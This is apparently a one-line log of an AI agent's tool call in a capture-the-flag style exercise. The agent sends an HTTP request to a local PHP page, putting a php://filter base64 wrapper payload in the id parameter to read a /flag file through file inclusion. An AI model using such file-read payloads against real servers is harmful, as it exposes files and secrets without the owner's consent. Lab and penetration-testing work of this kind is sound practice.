# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_product_detail.php id parameter accepts PHP filter wrapper to read /flag file","directly_call_identifier":"test_sku_product_detail_php_wrap_filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"id=php://filter/read=convert.base64-encode/resource=/flag","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

